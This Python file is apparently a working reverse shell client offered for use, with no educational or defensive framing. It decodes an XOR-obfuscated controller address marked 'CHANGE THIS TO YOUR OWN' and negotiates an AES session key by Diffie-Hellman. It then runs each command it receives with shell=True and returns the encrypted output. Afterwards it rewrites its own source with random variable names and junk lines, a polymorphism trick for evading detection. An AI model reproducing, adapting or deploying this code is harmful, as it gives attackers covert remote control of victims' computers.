import socket
import subprocess
import base64
import os
import random
import string
import re
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
from Crypto.Random import get_random_bytes
from cryptography.hazmat.primitives.asymmetric import dh
from cryptography.hazmat.primitives import serialization, hashes
from cryptography.hazmat.primitives.kdf.hkdf import HKDF
from cryptography.hazmat.backends import default_backend

def generate_random_name(prefix="", length=None):
    if length is None:
        length = random.randint(8, 15)
    chars = string.ascii_lowercase + string.digits
    return prefix + ''.join(random.choices(chars, k=length))

def g6439992fgfdh():
    try:
        with open(__file__, 'r', encoding='utf-8') as f:
            source = f.read()
        
        MARKER = "\n#==MUTABLE_START==\n"

        if MARKER not in source:
            print("Error, start not found")
            return
        
        parts = source.split(MARKER)
        #print(parts)
        static_part = parts[0] + MARKER + "\n"
        mutable_part = parts[1]
        #print(mutable_part)

        variable_map = {}

        def replace_var(match):
            var_name = match.group(1)
            if var_name in ['self', 'True', 'False', 'None', 'return', 'if', 'else', 'try', 'except', 'start', '__name__', '__main__', '__file__']:
                return match.group(0)
            
            if var_name not in variable_map:
                variable_map[var_name] = generate_random_name("_v_")
            
            return variable_map[var_name]
        
        mutable_part = re.sub(r'\b(_\w+)\b', replace_var, mutable_part) # target only variables with underscores

        lines = mutable_part.split('\n')
        new_lines = []

        for line in lines:
            new_lines.append(line)

            safe_to_inject = (
                not line.strip().endswith(':') and
                not line.strip().endswith(',') and
                not line.strip().endswith('(') and
                not line.strip().endswith('#') and random.random() < 0.2
            )

            if safe_to_inject:
                indent = len(line) - len(line.lstrip())
                junk_code = [
                    ' ' * indent + f"{generate_random_name('_tmp')} = {random.randint(1000, 9999)},",
                    ' ' * indent + f"# Build: {random.randint(10000, 99999)}",
                ]
                new_lines.append(random.choice(junk_code))

        mutable_part = '\n'.join(new_lines)

        new_source = static_part + mutable_part

        with open(__file__, 'w', encoding='utf-8') as f:
            f.write(new_source)
    
    except Exception as e:
        print(f"Error modifying code: {e}")

#==MUTABLE_START==
def _decode_conf(_encoded, _key=0x42):
    return ''.join(chr(_b ^ _key) for _b in _encoded)
_OBF_CONF = [115, 123, 112, 108, 115, 116, 122, 108, 122, 108, 115, 113, 118, 120, 123, 123, 123, 123] # CHANGE THIS TO YOUR OWN
def _encrypt_data(_plaintext, _key):
    if isinstance(_plaintext, str):
        _plaintext = _plaintext.encode('utf-8')
    _cipher = AES.new(_key, AES.MODE_CBC)
    _padded_data = pad(_plaintext, AES.block_size)
    _ciphertext = _cipher.encrypt(_padded_data)
    _encrypted = _cipher.iv + _ciphertext
    return base64.b64encode(_encrypted)
def _generate_dh_parameters():
    _parameters = dh.generate_parameters(generator=2, key_size=2048, backend=default_backend())
    return _parameters
def _client_dh_exchange(_sock):
    _params_bytes = _sock.recv(4096)
    _parameters = serialization.load_pem_parameters(
        _params_bytes, 
        backend=default_backend(),
    )
    _client_private_key = _parameters.generate_private_key()
    _client_public_key = _client_private_key.public_key()
    _client_public_bytes = _client_public_key.public_bytes(
        encoding=serialization.Encoding.PEM,
        format=serialization.PublicFormat.SubjectPublicKeyInfo,
    )
    _sock.send(_client_public_bytes)
    _server_public_bytes = _sock.recv(4096)
    _server_public_key = serialization.load_pem_public_key(
        _server_public_bytes,
        backend=default_backend(),
    )
    _shared_secret = _client_private_key.exchange(_server_public_key)
    _derived_key = HKDF(
        algorithm=hashes.SHA256(),
        length=32,
        salt=None,
        info=b'handshake data',
        backend=default_backend(),
    ).derive(_shared_secret)
    return _derived_key
def _decrypt_data(_ciphertext, _key):
    _encrypted = base64.b64decode(_ciphertext)
    _iv = _encrypted[:16]
    _actual_ciphertext = _encrypted[16:]
    _cipher = AES.new(_key, AES.MODE_CBC, _iv)
    _decrypted_padded = _cipher.decrypt(_actual_ciphertext)
    _decrypted = unpad(_decrypted_padded, AES.block_size)
    return _decrypted.decode('utf-8')
def _main():
    _config = _decode_conf(_OBF_CONF)
    _s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    _host, _port = _config.split(':')
    _port = int(_port)
    try:
        _s.connect((_host, _port))
        _sess_key = _client_dh_exchange(_s)
        while True:
            _encrypted_cmd = _s.recv(4096)
            print("Encrypted command from server: ", _encrypted_cmd)
            if not _encrypted_cmd:
                break
            _command = _decrypt_data(_encrypted_cmd, _sess_key)
            print("Decrypted command from server: ", _command)
            if _command.lower() in ['exit', 'quit']:
                break
            if _command.startswith('cd '):
                    try:
                        _new_dir = _command[3:].strip()
                        os.chdir(_new_dir)
                    except Exception as _e:
                        print(_e)
            else:
                try:
                    _cmd = subprocess.Popen(
                        _command,
                        shell=True,
                        stdout=subprocess.PIPE,
                        stderr=subprocess.PIPE,
                        stdin=subprocess.PIPE,
                    )
                    _stdout = _cmd.stdout.read()
                    _stderr = _cmd.stderr.read()
                    _output = (_stdout + _stderr).decode('utf-8', errors='ignore')
                except Exception as _e:
                    print(_e)
            _output = _output + f"\n{os.getcwd()}> "
            _encrypted_output = _encrypt_data(_output,_sess_key)
            _s.send(_encrypted_output)
    except Exception as _e:
        print(_e)
    finally:
        _s.close()
        g6439992fgfdh()
if __name__ == "__main__":
    _main()